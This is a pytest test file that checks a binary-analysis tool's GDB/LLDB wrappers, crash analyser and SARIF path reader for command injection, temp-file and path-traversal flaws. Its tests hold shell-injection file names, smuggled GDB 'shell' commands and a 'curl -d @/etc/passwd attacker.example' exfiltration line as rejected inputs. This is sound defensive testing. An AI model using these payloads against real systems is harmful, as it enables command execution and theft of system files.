"""Tests for debugger/crash_analyser security mitigations (CWE-78, CWE-59)."""

from pathlib import Path
from unittest.mock import patch, MagicMock

import pytest


class TestDebuggerNoPathInjection:
    """Verify debugger.py passes input via stdin, not in GDB scripts."""

    @pytest.fixture
    def debugger(self, tmp_path):
        from packages.binary_analysis.debugger import GDBDebugger
        binary = tmp_path / "test_binary"
        binary.write_text("fake")
        return GDBDebugger(binary)

    def _capture_gdb_script(self, debugger, method_name, input_file, **kwargs):
        """Call a debugger method and capture the GDB script it writes.

        Patches ``_sandbox_run`` (the function the debugger actually
        calls), not subprocess.run. See test_valid_address_accepted
        for why this boundary is the right one — patching
        subprocess.run can land in the sandbox engagement probe and
        cause the real spawn to fork on hosts that block userns.
        """
        captured = {}

        def fake_run(cmd, **kw):
            # Read the script file that was written
            for arg_idx, arg in enumerate(cmd):
                if arg == "-x" and arg_idx + 1 < len(cmd):
                    script_path = Path(cmd[arg_idx + 1])
                    if script_path.exists():
                        captured["script"] = script_path.read_text()
            captured["stdin"] = kw.get("stdin")
            result = MagicMock()
            result.stdout = "fake output"
            return result

        input_path = Path(input_file)
        input_path.parent.mkdir(parents=True, exist_ok=True)
        input_path.write_text("crash data")

        with patch(
            "packages.binary_analysis.debugger._sandbox_run",
            side_effect=fake_run,
        ):
            method = getattr(debugger, method_name)
            if kwargs:
                method(input_path, **kwargs)
            else:
                method(input_path)

        return captured

    def test_backtrace_no_path_in_script(self, debugger, tmp_path):
        input_file = tmp_path / "crash'; shell id; echo '.bin"
        captured = self._capture_gdb_script(debugger, "get_backtrace", input_file)
        assert "shell" not in captured["script"]
        assert str(input_file) not in captured["script"]
        assert "run" in captured["script"]
        assert captured["stdin"] is not None

    def test_registers_no_path_in_script(self, debugger, tmp_path):
        input_file = tmp_path / "evil$(whoami).bin"
        captured = self._capture_gdb_script(debugger, "get_registers", input_file)
        assert str(input_file) not in captured["script"]
        assert captured["stdin"] is not None

    def test_examine_memory_no_path_in_script(self, debugger, tmp_path):
        input_file = tmp_path / "crash`id`.bin"
        captured = self._capture_gdb_script(
            debugger, "examine_memory", input_file, address="0xdeadbeef"
        )
        assert str(input_file) not in captured["script"]
        assert captured["stdin"] is not None

    def test_script_contains_run_not_redirect(self, debugger, tmp_path):
        """Script should have bare 'run', not 'run < path'."""
        input_file = tmp_path / "normal.bin"
        captured = self._capture_gdb_script(debugger, "get_backtrace", input_file)
        lines = captured["script"].strip().split("\n")
        run_lines = [line for line in lines if line.strip().startswith("run")]
        for line in run_lines:
            assert "<" not in line, f"Script contains redirect: {line}"


class TestExamineMemoryAddressValidation:
    """Verify examine_memory() rejects addresses that would inject GDB commands.

    Yeah, not a live exploit path. CrashAnalyser validates addresses before they
    get here, GDB runs as the same user, and nothing currently passes untrusted
    input to this method. It's a public export though, so we do this correctly.
    """

    @pytest.fixture
    def debugger(self, tmp_path):
        from packages.binary_analysis.debugger import GDBDebugger
        binary = tmp_path / "test_binary"
        binary.write_text("fake")
        return GDBDebugger(binary)

    def test_valid_address_accepted(self, debugger, tmp_path):
        """Well-formed hex addresses must work."""
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        # Patch the sandbox-run boundary, not subprocess.run. The
        # debugger goes through ``core.sandbox.run`` which forks a
        # spawn child directly (the sandbox engagement probe is the
        # only thing that touches ``subprocess.run``). Patching
        # ``subprocess.run`` with returncode=0 makes the probe report
        # success → spawn proceeds → fork fails on hosts that block
        # unprivileged userns; the right boundary for "skip the
        # actual GDB run" is the sandbox call itself.
        from unittest.mock import patch, MagicMock
        with patch(
            "packages.binary_analysis.debugger._sandbox_run",
            return_value=MagicMock(stdout="", returncode=0),
        ):
            debugger.examine_memory(input_file, "0xdeadbeef")
            debugger.examine_memory(input_file, "0x0")
            debugger.examine_memory(input_file, "0xDEADBEEF")
            debugger.examine_memory(input_file, "0x7fff5fbff000")

    def test_newline_injection_rejected(self, debugger, tmp_path):
        """
        A newline in address would let an attacker inject a second GDB command.

        Example: address = "0x1234\\nshell curl -d @/etc/passwd attacker.example"
        Without validation this produces a GDB script line:
            x/64xb 0x1234
            shell curl -d @/etc/passwd attacker.example
        GDB's `shell` command executes the rest as an OS command.
        """
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        malicious = "0x1234\nshell curl -d @/etc/passwd attacker.example"
        with pytest.raises(ValueError, match="Invalid address"):
            debugger.examine_memory(input_file, malicious)

    def test_semicolon_injection_rejected(self, debugger, tmp_path):
        """Semicolons and other non-hex characters are rejected."""
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        for bad in ["0x1234; shell id", "$(id)", "`id`", "0x1234 extra", ""]:
            with pytest.raises(ValueError, match="Invalid address"):
                debugger.examine_memory(input_file, bad)

    def test_bare_integer_rejected(self, debugger, tmp_path):
        """Decimal addresses (no 0x prefix) are rejected — 0x is required."""
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        with pytest.raises(ValueError, match="Invalid address"):
            debugger.examine_memory(input_file, "1234567890")

    def test_overlong_address_rejected(self, debugger, tmp_path):
        """Addresses over 16 hex digits (64-bit max) are rejected."""
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        with pytest.raises(ValueError, match="Invalid address"):
            debugger.examine_memory(input_file, "0x" + "f" * 17)

    def test_non_string_address_rejected(self, debugger, tmp_path):
        """Non-str addresses raise ValueError, not TypeError."""
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        with pytest.raises(ValueError, match="Invalid address"):
            debugger.examine_memory(input_file, 0xdeadbeef)
        with pytest.raises(ValueError, match="Invalid address"):
            debugger.examine_memory(input_file, None)


class TestExamineMemoryByteCountValidation:
    """num_bytes is embedded verbatim into the GDB script. Guard it."""

    @pytest.fixture
    def debugger(self, tmp_path):
        from packages.binary_analysis.debugger import GDBDebugger
        binary = tmp_path / "test_binary"
        binary.write_text("fake")
        return GDBDebugger(binary)

    def test_newline_in_num_bytes_rejected(self, debugger, tmp_path):
        """A str num_bytes with a newline would inject — reject."""
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        with pytest.raises(ValueError, match="Invalid num_bytes"):
            debugger.examine_memory(input_file, "0xdead", "64\nshell id")

    def test_non_positive_rejected(self, debugger, tmp_path):
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        for bad in [0, -1, -64]:
            with pytest.raises(ValueError, match="Invalid num_bytes"):
                debugger.examine_memory(input_file, "0xdead", bad)

    def test_over_cap_rejected(self, debugger, tmp_path):
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        with pytest.raises(ValueError, match="Invalid num_bytes"):
            debugger.examine_memory(input_file, "0xdead", 4097)

    def test_bool_rejected(self, debugger, tmp_path):
        """bool is an int subclass; explicit reject."""
        input_file = tmp_path / "crash.bin"
        input_file.write_text("data")
        with pytest.raises(ValueError, match="Invalid num_bytes"):
            debugger.examine_memory(input_file, "0xdead", True)


class TestDebuggerTempFile:
    """Verify debugger.py uses random temp files and cleans them up."""

    @pytest.fixture
    def debugger(self, tmp_path):
        from packages.binary_analysis.debugger import GDBDebugger
        binary = tmp_path / "test_binary"
        binary.write_text("fake")
        return GDBDebugger(binary)

    def test_no_predictable_path(self, debugger, tmp_path):
        """Script file should NOT be at /tmp/raptor_gdb_script.txt."""
        script_paths = []

        def fake_run(cmd, **kw):
            for i, arg in enumerate(cmd):
                if arg == "-x" and i + 1 < len(cmd):
                    script_paths.append(cmd[i + 1])
            r = MagicMock()
            r.stdout = "fake"
            return r

        with patch(
            "packages.binary_analysis.debugger._sandbox_run",
            side_effect=fake_run,
        ):
            debugger.run_commands(["run", "quit"])

        assert script_paths
        assert script_paths[0] != "/tmp/raptor_gdb_script.txt"
        assert ".raptor_gdb_" in script_paths[0]

    def test_temp_file_cleaned_up(self, debugger, tmp_path):
        """Script file should be deleted after GDB runs."""
        script_paths = []

        def fake_run(cmd, **kw):
            for i, arg in enumerate(cmd):
                if arg == "-x" and i + 1 < len(cmd):
                    script_paths.append(cmd[i + 1])
                    assert Path(cmd[i + 1]).exists(), "Script should exist during GDB run"
            r = MagicMock()
            r.stdout = "fake"
            return r

        with patch(
            "packages.binary_analysis.debugger._sandbox_run",
            side_effect=fake_run,
        ):
            debugger.run_commands(["run", "quit"])

        assert script_paths
        assert not Path(script_paths[0]).exists(), "Script should be cleaned up after"

    def test_temp_file_cleaned_up_on_error(self, debugger, tmp_path):
        """Script file should be deleted even if GDB fails."""
        import subprocess as sp

        # Patch at the sandbox-run boundary, not subprocess.run.
        # debugger.run_commands calls ``_sandbox_run(cmd, ...)``; the
        # ONLY caller of ``subprocess.run`` in this code path is the
        # sandbox engagement probe, and patching it (with
        # returncode=0) makes the probe report success → the spawn
        # then forks for real → fails on hosts that block
        # unprivileged userns. Patching ``_sandbox_run`` directly
        # bypasses both probe and spawn cleanly.
        binary_dir = debugger.binary.parent

        with patch(
            "packages.binary_analysis.debugger._sandbox_run",
            side_effect=sp.TimeoutExpired("gdb", 30),
        ):
            try:
                debugger.run_commands(["run", "quit"])
            except sp.TimeoutExpired:
                pass

        # Cleanup must fire even when the underlying call timed
        # out — debugger.run_commands uses try/finally for unlink.
        leftover_scripts = list(binary_dir.glob(".raptor_gdb_*.txt"))
        assert leftover_scripts == [], (
            f"GDB scripts not cleaned up after error: {leftover_scripts}"
        )


class TestLLDBNoPathInjection:
    """Verify LLDB script doesn't contain input file path."""

    def test_lldb_script_no_input_path(self, tmp_path):
        """LLDB process launch should not contain -i {input_file}."""
        from packages.binary_analysis.crash_analyser import CrashAnalyser

        binary = tmp_path / "test_binary"
        binary.write_text("fake")
        input_file = tmp_path / "crash'; shell id'.bin"
        input_file.write_text("crash data")

        with patch.object(CrashAnalyser, '_detect_debugger', return_value='lldb'), \
             patch.object(CrashAnalyser, '_check_tool_availability', return_value={}), \
             patch.object(CrashAnalyser, '_load_symbol_table', return_value={}):
            analyser = CrashAnalyser(str(binary))

        captured_scripts = []
        captured = {}

        def fake_run(cmd, **kw):
            for i, arg in enumerate(cmd):
                if arg == "-s" and i + 1 < len(cmd):
                    script = Path(cmd[i + 1])
                    if script.exists():
                        captured_scripts.append(script.read_text())
            captured["stdin"] = kw.get("stdin")
            r = MagicMock()
            r.stdout = "fake output"
            r.stderr = ""
            r.returncode = 0
            return r

        # Patch the *imported* `_sandbox_run` symbol inside
        # `packages.binary_analysis.crash_analyser` rather than the
        # top-level `subprocess.run`. Pre-fix the test patched
        # `subprocess.run`, but `_run_lldb_analysis` invokes
        # `_sandbox_run` (imported at module top as
        # `from core.sandbox import run as _sandbox_run`). The
        # `subprocess.run` patch never fired, the fake_run
        # callback was never invoked, `captured_scripts` stayed
        # empty, and the post-FIO14 assertion (which fails loud
        # on empty captures) tripped vacuously.
        # Patch the actual call site so the script-write +
        # path-injection invariant gets exercised.
        with patch(
            "packages.binary_analysis.crash_analyser._sandbox_run",
            side_effect=fake_run,
        ):
            try:
                analyser._run_lldb_analysis(input_file)
            except Exception:
                pass

        # REQUIRE that at least one script was captured. Pre-fix
        # the assertion was guarded by `if captured_scripts:`,
        # so a regression that caused `_run_lldb_analysis` to
        # exit BEFORE writing the LLDB script (e.g. the binary-
        # validation early-return, an exception in the script-
        # building code path, a future refactor that moved the
        # subprocess invocation out of the function) would leave
        # `captured_scripts` empty and the test would PASS
        # vacuously — exactly the false-positive shape cluster
        # 720 fixed for the GDB equivalent. Make the test fail
        # loud if no scripts got written; that's the contract
        # we're testing.
        assert captured_scripts, (
            "LLDB analysis didn't write any script — assertion vacuous. "
            "Either _run_lldb_analysis short-circuited or the test setup "
            "failed to mock subprocess correctly."
        )
        for script in captured_scripts:
            assert str(input_file) not in script, \
                f"Input file path found in LLDB script: {script[:200]}"
            assert "-i " not in script or str(input_file) not in script, \
                "LLDB script should not use -i with input file path"


class TestPathTraversal:
    """Verify SARIF file paths are validated against repo root."""

    def test_path_traversal_blocked(self, tmp_path):
        """Paths escaping the repo root should be blocked."""
        from packages.llm_analysis.agent import VulnerabilityContext

        repo = tmp_path / "repo"
        repo.mkdir()
        (repo / "safe.py").write_text("print('hello')\n")

        secret = tmp_path / "secret.txt"
        secret.write_text("TOP SECRET")

        finding = {
            "finding_id": "TEST-001",
            "rule_id": "test",
            "file": "../secret.txt",
            "startLine": 1,
            "endLine": 1,
            "snippet": "",
            "message": "test",
            "level": "warning",
            "has_dataflow": False,
        }

        ctx = VulnerabilityContext(finding, repo)
        result = ctx._read_code_at_location("../secret.txt", 1)
        assert "Path traversal blocked" in result
        assert "TOP SECRET" not in result

    def test_legitimate_relative_path_allowed(self, tmp_path):
        """Paths that stay within repo root should work."""
        from packages.llm_analysis.agent import VulnerabilityContext

        repo = tmp_path / "repo"
        src = repo / "src"
        src.mkdir(parents=True)
        (src / "app.py").write_text("line1\nline2\nline3\n")

        finding = {
            "finding_id": "TEST-002",
            "rule_id": "test",
            "file": "src/app.py",
            "startLine": 2,
            "endLine": 2,
            "snippet": "",
            "message": "test",
            "level": "warning",
            "has_dataflow": False,
        }

        ctx = VulnerabilityContext(finding, repo)
        result = ctx._read_code_at_location("src/app.py", 2)
        assert "line2" in result

    def test_dotdot_within_repo_allowed(self, tmp_path):
        """Paths with .. that resolve within repo should work."""
        from packages.llm_analysis.agent import VulnerabilityContext

        repo = tmp_path / "repo"
        (repo / "lib").mkdir(parents=True)
        (repo / "lib" / "utils.py").write_text("def helper():\n    pass\n")

        finding = {
            "finding_id": "TEST-003",
            "rule_id": "test",
            "file": "src/../lib/utils.py",
            "startLine": 1,
            "endLine": 1,
            "snippet": "",
            "message": "test",
            "level": "warning",
            "has_dataflow": False,
        }

        ctx = VulnerabilityContext(finding, repo)
        result = ctx._read_code_at_location("src/../lib/utils.py", 1)
        assert "helper" in result

    def test_file_uri_prefix_handled(self, tmp_path):
        """file:// prefix should be stripped correctly."""
        from packages.llm_analysis.agent import VulnerabilityContext

        repo = tmp_path / "repo"
        repo.mkdir()
        (repo / "app.py").write_text("vulnerable_code\n")

        finding = {
            "finding_id": "TEST-004",
            "rule_id": "test",
            "file": "file://app.py",
            "startLine": 1,
            "endLine": 1,
            "snippet": "",
            "message": "test",
            "level": "warning",
            "has_dataflow": False,
        }

        ctx = VulnerabilityContext(finding, repo)
        result = ctx._read_code_at_location("file://app.py", 1)
        assert "vulnerable_code" in result


class TestCrashAnalyserScriptSandboxVisibility:
    """Debugger command scripts live in the run's scratch folder.

    The mount-namespace sandbox gives the child a fresh tmpfs at /tmp: a
    script in a folder that was not granted is invisible there, and gdb -batch
    exits 0 after silently failing to read it (empty analysis, no error
    signal). The scratch folder is the sandbox output, so it is visible, and it
    is the only folder that the target may write: never the binary's folder,
    which can hold the campaign and its reports.
    """

    @staticmethod
    def _make_analyser(tmp_path):
        from packages.binary_analysis.crash_analyser import CrashAnalyser

        binary = tmp_path / "bindir" / "target"
        binary.parent.mkdir()
        binary.write_bytes(b"\x7fELF")
        analyser = CrashAnalyser.__new__(CrashAnalyser)
        analyser.binary = binary
        return analyser

    @staticmethod
    def _capture_script_paths(monkeypatch, flag):
        captured = {"paths": [], "existed": [], "granted": []}

        def fake_run(cmd, **kw):
            for i, arg in enumerate(cmd):
                if arg == flag and i + 1 < len(cmd):
                    p = Path(cmd[i + 1])
                    captured["paths"].append(p)
                    captured["existed"].append(p.exists())
                    captured["granted"].append((Path(kw["target"]), Path(kw["output"])))
                    # The program still starts in its own folder.
                    assert kw["cwd"] == kw["target"]
            r = MagicMock()
            r.stdout = "Program received signal SIGSEGV"
            r.stderr = ""
            r.returncode = 0
            return r

        monkeypatch.setattr(
            "packages.binary_analysis.crash_analyser._sandbox_run", fake_run,
        )
        return captured

    @staticmethod
    def _check(analyser, captured):
        folder = analyser.binary.parent.resolve()
        for path, existed, (target, output) in zip(
                captured["paths"], captured["existed"], captured["granted"], strict=True):
            assert existed, "the script must exist while the debugger runs"
            assert (path.parent, target) == (output, folder)
            assert output != folder and folder not in output.parents
            assert not output.exists()  # Cleaned up afterwards.
        assert [entry.name for entry in folder.iterdir()] == ["target"]

    def test_gdb_script_written_in_scratch_folder(self, tmp_path, monkeypatch):
        analyser = self._make_analyser(tmp_path)
        input_file = tmp_path / "crash.bin"
        input_file.write_bytes(b"A")

        captured = self._capture_script_paths(monkeypatch, "-x")
        analyser._run_gdb_analysis_internal(input_file)

        assert captured["paths"], "GDB was never invoked with -x <script>"
        self._check(analyser, captured)

    def test_lldb_scripts_written_in_scratch_folder(self, tmp_path, monkeypatch):
        analyser = self._make_analyser(tmp_path)
        input_file = tmp_path / "crash.bin"
        input_file.write_bytes(b"A")

        captured = self._capture_script_paths(monkeypatch, "-s")
        analyser._run_lldb_analysis(input_file)
        analyser._run_lldb_fallback(input_file)

        assert len(captured["paths"]) == 2
        self._check(analyser, captured)

    def test_the_sanitizer_run_writes_only_to_the_scratch_folder(self, tmp_path, monkeypatch):
        analyser = self._make_analyser(tmp_path)
        input_file = tmp_path / "crash.bin"
        input_file.write_bytes(b"A")
        seen = []

        def fake_run(_cmd, **kw):
            seen.append((Path(kw["output"]), kw["cwd"], kw["target"]))
            return MagicMock(stdout="", stderr="", returncode=-11)
        monkeypatch.setattr("packages.binary_analysis.crash_analyser._sandbox_run", fake_run)
        analyser._run_asan_analysis(input_file)

        folder = analyser.binary.parent.resolve()
        [(output, cwd, target)] = seen
        assert output != folder and folder not in output.parents and not output.exists()
        assert cwd == target == str(folder)
